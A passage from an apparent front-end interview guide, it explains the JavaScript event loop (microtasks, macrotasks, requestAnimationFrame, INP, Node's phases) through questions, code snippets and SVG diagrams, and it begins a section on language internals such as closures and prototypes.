  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="174.0,54.0 193.0,54.0"/>
  <path d="M200.0,54.0L193.0,58.0L193.0,50.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="200" y="39" width="32" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="216.0" y="58.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">1</text>
  <rect x="238" y="39" width="32" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="254.0" y="58.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">3</text>
  <rect x="276" y="39" width="32" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="292.0" y="58.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">6</text>
  <rect x="14" y="92" width="160" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="94" y="109" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">2. Microtasks drain</text>
  <text x="94" y="125" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">in the order queued</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="94.0,74.0 94.0,85.0"/>
  <path d="M94.0,92.0L90.0,85.0L98.0,85.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="174.0,112.0 193.0,112.0"/>
  <path d="M200.0,112.0L193.0,116.0L193.0,108.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="200" y="97" width="32" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="216.0" y="116.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">4</text>
  <rect x="238" y="97" width="32" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="254.0" y="116.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">5</text>
  <text x="284" y="109" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">4: rest of f()</text>
  <text x="284" y="125" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">5: the .then()</text>
  <rect x="14" y="150" width="160" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="94" y="167" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">3. Next macrotask</text>
  <text x="94" y="183" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">the setTimeout</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="94.0,132.0 94.0,143.0"/>
  <path d="M94.0,150.0L90.0,143.0L98.0,143.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="174.0,170.0 193.0,170.0"/>
  <path d="M200.0,170.0L193.0,174.0L193.0,166.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="200" y="155" width="32" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="216.0" y="174.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">2</text>
  <text x="200" y="229" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">await splits f: logging 3 is synchronous, and all that</text>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">follows the await becomes a microtask.</text>
</svg>
```

Walk-through: `'1'` sync. `setTimeout` → macrotask `'2'`. `f()` runs synchronously up to the `await`: logs `'3'`, then `await null` schedules the **continuation** (`'4'`) as a microtask and returns. `Promise…then` queues `'5'` as a microtask (after `'4'`, since it was queued after). `'6'` sync. Script ends → drain microtasks in order: `'4'`, then `'5'`. Next macrotask: `'2'`. The key teaching point: **`await` splits the function** — everything after it becomes a microtask continuation.

### Q5. Is `setTimeout(fn, 0)` actually zero milliseconds?

No. Two reasons it's never truly immediate:

1. It queues a **macrotask**, so `fn` can't run until the current task finishes *and* all pending microtasks drain — arbitrarily long if either is busy.
2. The HTML spec **clamps** nested timers to a minimum (~**4ms** after 5 levels of nesting), and browsers throttle timers in background tabs.

```javascript
setTimeout(() => console.log('later'), 0);
Promise.resolve().then(() => console.log('sooner')); // runs first
// heavy synchronous work here delays 'later' by however long it takes
for (let i = 0; i < 1e9; i++) {}
```

So `setTimeout(fn, 0)` means "run `fn` as a new task as soon as possible," not "run now." For "as soon as possible, before the next paint/task," you want a **microtask** (`queueMicrotask`/`Promise.resolve().then`). For "yield to the browser but sooner than a clamped timer," `MessageChannel`/`postMessage` gives a ~0ms macrotask without the 4ms clamp.

### Q6. `setTimeout(0)` vs `Promise.resolve().then()` vs `queueMicrotask` — when would you reach for each?

- **`Promise.resolve().then(fn)` / `queueMicrotask(fn)`** — schedule a **microtask**: runs after the current synchronous code but **before** the next render and next macrotask. Use to "run right after current code, before the browser does anything else" — e.g. batching state updates, deferring a callback without yielding to paint. Danger: a flood of them can **starve rendering**.
- **`setTimeout(fn, 0)`** — schedule a **macrotask**: yields to the browser (lets it render, process input) before running. Use to break up long work, or to run *after* a paint. Subject to the ~4ms clamp.
- **`MessageChannel` / `postMessage`** — a macrotask with **no clamp**; the standard trick for "yield to the event loop as fast as possible" (React's scheduler uses it).

Rule of thumb: microtask = "before paint, right now-ish"; macrotask = "after giving the browser a turn."

### Q7. Why does an infinite (or heavy) microtask loop freeze the page, but a chain of setTimeouts doesn't?

Because **the microtask queue must fully drain before rendering** — the browser never gets to paint until it's empty.

```javascript
// FREEZES: microtasks reschedule themselves, queue never empties → no paint, ever
function spin() { Promise.resolve().then(spin); }
spin();

// DOES NOT freeze: each setTimeout is a separate macrotask;
// the browser renders and handles input BETWEEN them
function tick() { setTimeout(tick, 0); }
tick();
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 240" role="img" aria-label="Self-queuing microtasks never let the loop reach rendering, while chained timers leave a turn between tasks" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Microtasks can starve the paint</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Promise.then that queues itself</text>
  <rect x="14" y="50" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="34.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">micro</text>
  <rect x="58" y="50" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="78.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">micro</text>
  <rect x="102" y="50" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="122.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">micro</text>
  <rect x="146" y="50" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="166.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">micro</text>
  <rect x="190" y="50" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="210.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">micro</text>
  <rect x="234" y="50" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="254.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">micro</text>
  <rect x="278" y="50" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="298.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">micro</text>
  <text x="334" y="67" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">...</text>
  <text x="14" y="94" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">The queue is never empty: no paint, no input, a frozen tab.</text>
  <text x="14" y="132" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">setTimeout that sets itself again</text>
  <rect x="14" y="140" width="44" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="36.0" y="157.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">timer</text>
  <rect x="62" y="140" width="68" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="96.0" y="157.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">browser</text>
  <rect x="134" y="140" width="44" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="156.0" y="157.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">timer</text>
  <rect x="182" y="140" width="68" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="216.0" y="157.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">browser</text>
  <rect x="254" y="140" width="44" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="276.0" y="157.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">timer</text>
  <rect x="302" y="140" width="68" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="336.0" y="157.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">browser</text>
  <text x="14" y="184" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Between timers the browser can paint and handle input.</text>
  <text x="200" y="215" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The loop drains every microtask before it moves on,</text>
  <text x="200" y="232" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">but takes only one macrotask per turn.</text>
</svg>
```

With recursive microtasks the loop is stuck in the "drain microtasks" step forever, so style/layout/paint and input handling never run — the tab hangs. With `setTimeout`, each callback is one macrotask; the loop completes a turn, renders, processes events, then takes the next timer. This is the mechanical reason to prefer macrotasks (or a Worker) for chunking long work.

### Q8. Where does `requestAnimationFrame` run in the loop, and why use it for animation?

`requestAnimationFrame(cb)` runs `cb` **just before the browser paints**, once per frame (~16.6ms at 60fps), *after* microtasks and *before* style/layout/paint.

```text
task → drain microtasks → [rAF callbacks] → style → layout → paint → composite → next task
```

Why it's the right tool for visual updates:
- It's **synchronized with the display refresh**, so you update exactly once per frame — no wasted work, no tearing.
- It's **paused in background tabs**, saving CPU/battery (unlike `setInterval`).
- Because it runs right before paint, DOM writes you make are painted **this** frame with no extra reflow.

```javascript
function animate(now) {
  el.style.transform = `translateX(${x(now)}px)`; // one write per frame
  requestAnimationFrame(animate);
}
requestAnimationFrame(animate);
```

Using `setTimeout` for animation instead gives unsynchronized, jittery frames. For visual work, rAF; for CPU work off the critical path, `requestIdleCallback` or a Worker.

### Q9. Walk me through how rendering interleaves with JavaScript.

The browser can only render **between tasks**, after microtasks drain, and only when it decides a frame is due. One conceptual frame:

```text
┌── event loop turn ──────────────────────────────────────────┐
│ 1. run one macrotask (e.g. a click handler, a timer)         │
│ 2. drain ALL microtasks (promise reactions)                  │
│ 3. if a frame is due:                                         │
│      a. run requestAnimationFrame callbacks                   │
│      b. recalc style → layout, ResizeObserver callbacks       │
│      c. IntersectionObserver callbacks, paint → composite     │
│ 4. if idle time remains: requestIdleCallback                  │
└──────────────────────────────────────────────────────────────┘
```

The consequence every senior internalizes: **your JavaScript and rendering share one thread and take turns.** If step 1 or 2 takes 200ms, the browser can't reach step 3 — the frame is dropped, the UI freezes, input feels laggy. "60fps" means the whole turn must fit in ~16.6ms. This is the bridge to the runtime-performance topic.

### Q10. What does "blocking the main thread" mean and why is it bad?

The main thread runs JS **and** style/layout/paint **and** input handling. A long **synchronous** task monopolizes it, so during that time: no rendering (frozen UI), no scroll/click response (dropped or delayed input), no animation.

```javascript
// blocks for ~ seconds: nothing paints, clicks queue up unresponsive
button.addEventListener('click', () => {
  const rows = [];
  for (let i = 0; i < 5e7; i++) rows.push(expensive(i)); // long task
  render(rows);
});
```

Because JS **runs to completion**, the browser can't interrupt this to paint or handle the next click. That's a **long task** (>50ms) and the direct cause of poor **INP**. Fixes: break the work into chunks across macrotasks (`setTimeout`/`MessageChannel`/`scheduler.yield()`), move CPU work to a **Web Worker** (no DOM, but frees the main thread), virtualize large lists, or debounce/throttle high-frequency handlers.

### Q11. Do promises run on a separate thread?

No. This is a common misconception. The **promise executor runs synchronously on the main thread**, and `.then/.catch/.finally` reactions are just **microtasks** scheduled on the same thread.

```javascript
console.log('start');
new Promise((resolve) => {
  console.log('executor');   // SYNC — runs immediately, main thread
  resolve();
}).then(() => console.log('then'));  // microtask — deferred
console.log('end');
// start, executor, end, then
```

What *can* be off-thread is the **underlying async operation** wrapped by the promise — e.g. `fetch` does network I/O on the browser's network thread, a timer counts down on a timer thread. But when it completes, the promise's reaction is queued as a microtask and runs on the main thread when the stack clears. Promises are a *scheduling* abstraction, not a *threading* one — that's what Web Workers are for.

### Q12. What's the bug here, and how do you fix it?

```javascript
async function loadAll(ids) {
  const results = [];
  for (const id of ids) {
    results.push(await fetch(`/api/items/${id}`).then(r => r.json()));
  }
  return results;
}
```

The bug is **accidental serialization**: `await` inside the loop waits for each request to *fully complete* before starting the next, so N requests take N round-trips in series — a classic **request waterfall**. For independent requests this is needlessly slow.

Fix: fire them in **parallel** and await together.

```javascript
async function loadAll(ids) {
  return Promise.all(
    ids.map(id => fetch(`/api/items/${id}`).then(r => r.json()))
  );
}
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 254" role="img" aria-label="Awaiting in a loop runs three requests one after another, Promise.all runs them at the same time" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">await in a loop is a request waterfall</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">await inside the loop: the sum</text>
  <rect x="14" y="50" width="110" height="20" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="69.0" y="64.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">item 1</text>
  <rect x="124" y="74" width="80" height="20" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="164.0" y="88.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">item 2</text>
  <rect x="204" y="98" width="130" height="20" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="269.0" y="112.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">item 3</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" stroke-dasharray="5 4" points="334.0,48.0 334.0,122.0"/>
  <text x="340" y="112" text-anchor="start" font-size="11.5" fill="var(--accent)">done</text>
  <text x="14" y="146" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Promise.all: the slowest</text>
  <rect x="14" y="154" width="110" height="20" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="69.0" y="168.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">item 1</text>
  <rect x="14" y="178" width="80" height="20" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="54.0" y="192.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">item 2</text>
  <rect x="14" y="202" width="130" height="20" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="79.0" y="216.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">item 3</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" stroke-dasharray="5 4" points="144.0,152.0 144.0,226.0"/>
  <text x="150" y="192" text-anchor="start" font-size="11.5" fill="var(--accent)">done</text>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Illustrative times. Right only if the requests are independent.</text>
</svg>
```

Now all requests start at once and you wait for the slowest, not the sum. Use `Promise.allSettled` if you want partial success, and add concurrency limiting (a pool) if N is huge to avoid hammering the server / hitting the ~6-connection HTTP/1.1 limit. Only keep the sequential `await`-in-loop when each request genuinely depends on the previous one's result.

### Q13. What's the difference between `queueMicrotask`, `Promise.resolve().then`, and `MutationObserver` for scheduling a microtask?

All three schedule a **microtask** (runs after current sync code, before next macrotask/paint), but differ in ergonomics and history:

- **`queueMicrotask(fn)`** — the purpose-built, explicit API. Cleanest; no promise allocation, errors surface as uncaught exceptions rather than rejections.
- **`Promise.resolve().then(fn)`** — the classic idiom; works everywhere, but allocates a promise and swallows thrown errors into rejections.
- **`MutationObserver`** — the *original* microtask hack (pre-`queueMicrotask`): observe a dummy DOM node and mutate it to trigger a microtask. Now obsolete for scheduling; use it for its real purpose — reacting to DOM changes.

```javascript
queueMicrotask(() => console.log('cleanest'));
Promise.resolve().then(() => console.log('classic'));
```

Prefer `queueMicrotask` when you just need "run at end of current microtask checkpoint." Reserve `MutationObserver` for actually observing DOM mutations.

### Q14. How would you break up a long task to keep the UI responsive?

Slice the work into chunks and **yield to the event loop** between them so the browser can render and handle input. The tradeoff: microtasks don't yield to paint (they drain first), so you need **macrotasks** or the modern scheduler API.

```javascript
// yield with MessageChannel (no 4ms clamp) — process in chunks
async function processInChunks(items, work) {
  const channel = new MessageChannel();
  const yieldToLoop = () =>
    new Promise(res => { channel.port1.onmessage = () => res(); channel.port2.postMessage(0); });

  for (let i = 0; i < items.length; i++) {
    work(items[i]);
    if (i % 100 === 0) await yieldToLoop(); // let the browser paint/respond
  }
}
```

Modern option: **`scheduler.yield()`** (and `scheduler.postTask` with priorities) is the standardized way to yield and resume with good priority. For pure CPU work with no DOM needs, prefer a **Web Worker** — it runs truly in parallel and never blocks the main thread at all. Yielding trades total throughput for responsiveness/INP; Workers give you both at the cost of message-passing complexity.

### Q15. How does the event loop connect to INP and Core Web Vitals?

**INP (Interaction to Next Paint)** measures the latency from a user interaction (click, tap, key) to the **next frame the browser paints** in response. The event loop is exactly the machinery that determines that latency:

1. The interaction queues an **input task** (macrotask).
2. It can't run until the current task finishes and microtasks drain.
3. Your event handler runs (its duration counts).
4. Microtasks from the handler drain.
5. Only *then* can the browser render the response frame.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 222" role="img" aria-label="A click waits for a running task, then its handler and microtasks run, then the frame is rendered" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">INP: from the click to the next paint</text>
  <rect x="14" y="78" width="132" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="80.0" y="97.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">long task</text>
  <rect x="148" y="78" width="74" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="185.0" y="97.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">handler</text>
  <rect x="224" y="78" width="80" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="264.0" y="97.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">microtasks</text>
  <rect x="306" y="78" width="58" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="335.0" y="97.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">render</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="62.0,52.0 62.0,71.0"/>
  <path d="M62.0,78.0L58.0,71.0L66.0,71.0Z" fill="var(--accent)"/>
  <text x="62" y="46" text-anchor="middle" font-size="12.5" font-weight="600" fill="var(--accent)">click</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="364.0,52.0 364.0,71.0"/>
  <path d="M364.0,78.0L360.0,71.0L368.0,71.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="364" y="46" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">paint</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="69.0,126.0 357.0,126.0"/>
  <path d="M364.0,126.0L357.0,130.0L357.0,122.0Z" fill="var(--accent)"/>
  <path d="M62.0,126.0L69.0,122.0L69.0,130.0Z" fill="var(--accent)"/>
  <text x="213" y="144" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">INP counts all of this: good is 200ms or less</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="69.0,164.0 139.0,164.0"/>
  <path d="M146.0,164.0L139.0,168.0L139.0,160.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M62.0,164.0L69.0,160.0L69.0,168.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="152" y="168" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">input waits for the task already running</text>
  <text x="200" y="197" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Shorten any part: split the long task,</text>
  <text x="200" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">keep the handler light, defer what is not urgent.</text>
</svg>
```

So INP is hurt by: a **long task already running** when the input arrives (input waits), a **slow handler**, and **heavy microtask/rendering work** before paint. The fixes are all event-loop moves: eliminate long tasks (chunk or offload to a Worker), keep handlers light, defer non-urgent work with `setTimeout`/`scheduler.postTask`, and avoid synchronous layout in handlers. "Good INP" (≤200ms) essentially means "no long tasks between the click and the paint."

### Q16. Node's event loop vs the browser's — what's different?

Same core idea (single-threaded JS, off-thread I/O via a loop), different implementation and extra queues. Worth a sentence so you don't assume browser ordering in Node:

- **Browser**: HTML-spec event loop; one macrotask per turn, drain microtasks, then render (rAF/paint). Task sources are timers, DOM events, I/O.
- **Node**: libuv-based loop with **distinct phases** run in a fixed order — *timers* (`setTimeout`/`setInterval`), *pending callbacks*, *poll* (I/O), *check* (`setImmediate`), *close*. It adds **`process.nextTick`** (drains *before* the Promise microtask queue — even higher priority) and has no rendering step or rAF.

```javascript
// Node-specific ordering
setTimeout(() => console.log('timeout'), 0);
setImmediate(() => console.log('immediate'));
Promise.resolve().then(() => console.log('promise'));
process.nextTick(() => console.log('nextTick'));
// nextTick, promise, then timeout/immediate (order between those two varies)
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 284" role="img" aria-label="Node's loop goes through timers, pending callbacks, poll, check and close, then starts again" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Node's event loop runs in phases</text>
  <rect x="60" y="32" width="140" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="49.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">timers</text>
  <text x="212" y="49" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">setTimeout, setInterval</text>
  <rect x="60" y="70" width="140" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="87.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">pending callbacks</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="130.0,58.0 130.0,63.0"/>
  <path d="M130.0,70.0L126.0,63.0L134.0,63.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="60" y="108" width="140" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="125.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">poll</text>
  <text x="212" y="125" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">I/O</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="130.0,96.0 130.0,101.0"/>
  <path d="M130.0,108.0L126.0,101.0L134.0,101.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="60" y="146" width="140" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="163.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">check</text>
  <text x="212" y="163" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">setImmediate</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="130.0,134.0 130.0,139.0"/>
  <path d="M130.0,146.0L126.0,139.0L134.0,139.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="60" y="184" width="140" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="201.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">close</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="130.0,172.0 130.0,177.0"/>
  <path d="M130.0,184.0L126.0,177.0L134.0,177.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="60.0,197.0 30.0,197.0 30.0,45.0 53.0,45.0"/>
  <path d="M60.0,45.0L53.0,49.0L53.0,41.0Z" fill="var(--accent)"/>
  <rect x="14" y="224" width="180" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="104.0" y="241.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">process.nextTick queue</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="194.0,237.0 207.0,237.0"/>
  <path d="M214.0,237.0L207.0,241.0L207.0,233.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="214" y="224" width="172" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300.0" y="241.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Promise microtasks</text>
  <text x="200" y="276" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">nextTick drains before promises. There is no paint step.</text>
</svg>
```

The portable lesson: microtasks-before-macrotasks holds in both, but Node adds phases and `process.nextTick`, and there's no paint. See the Concurrency primer for the general scheduling model.

## JavaScript Language Internals

### Summary

**What this topic covers**

The language-semantics questions interviewers use to probe whether you actually understand JavaScript rather than pattern-matching syntax — the "what does this log and why" territory. Since there's no separate JS-language primer in this app, the front-end-critical internals live here. Five concern areas: (1) **closures** — how functions capture their lexical environment, the memory implications, and the classic loop-variable bug; (2) the **prototype chain** — `[[Prototype]]`, delegation, and how `class` desugars onto it; (3) **`this` binding** — the five rules (default, implicit, explicit, `new`, arrow) that decide what `this` is; (4) **execution semantics** — **hoisting**, the **TDZ**, lexical **scope**, and `var`/`let`/`const`; and (5) **coercion & modules** — `==` vs `===`, truthiness, and **ESM vs CommonJS**. The 16 questions are deliberately code-first: you'll be handed a snippet and asked to predict output and justify it. Get these right and you signal you can debug the weird stuff; get them wrong and every senior in the room notices. Closures also tie back to the memory model in [[the-javascript-engine]], and the loop-var bug intersects [[the-event-loop-async-js]].

**Mental model**

Two ideas unlock most of this topic. First, **scope is lexical (determined by where code is written), but `this` is dynamic (determined by how a function is called)** — conflating these two is the #1 source of confusion. A closure "remembers" the variables in the scope it was *defined* in, forever, regardless of where it's later called. But `this` inside a normal function is decided fresh at each **call site** by which of five rules applies. Second, **almost everything is an object with a hidden link to another object** — its prototype. When you read a property, the engine walks the `[[Prototype]]` chain until it finds it or hits `null`. `class` is sugar over this: methods live on the prototype, shared by all instances. Arrow functions are the pragmatic fix that collapses the `this` complexity: they have **no own `this`**, so they lexically inherit it like any other variable. Hold "lexical scope + prototype delegation + call-site `this`" in your head and the puzzles become mechanical.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 333" role="img" aria-label="Reading dog.eats misses on dog and is found on animal through the prototype link; dog.flies runs on to null and gives undefined" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
